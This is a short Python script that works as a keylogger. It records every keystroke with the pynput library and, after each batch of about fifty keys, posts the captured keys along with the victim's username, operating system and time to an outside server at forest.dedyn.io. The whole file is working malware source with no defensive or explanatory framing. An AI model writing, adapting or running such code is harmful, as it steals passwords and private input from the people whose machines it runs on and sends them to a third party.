from pynput.keyboard import Key, Listener
from requests import post
from os import environ
from platform import system
from time import ctime

URL = "http://forest.dedyn.io:8081/"
keys_list = []
username = environ.get('USERNAME')
oper_sys = system()

def send_data(data):
    post(URL, json=data)

def on_press(key):
    global keys_list
    keys_list.append(key)
    # print(f"{key}")
    if len(keys_list) > 50:
        sysinfo = [f"OS: {oper_sys}", "|", f"Username: {username}", "|", f"Time: {ctime()}"]
        result = " ".join(map(str, keys_list))
        send_data(sysinfo)
        send_data(result)
        keys_list = []
        result = ""


with Listener(on_press=on_press) as listener:
    listener.join()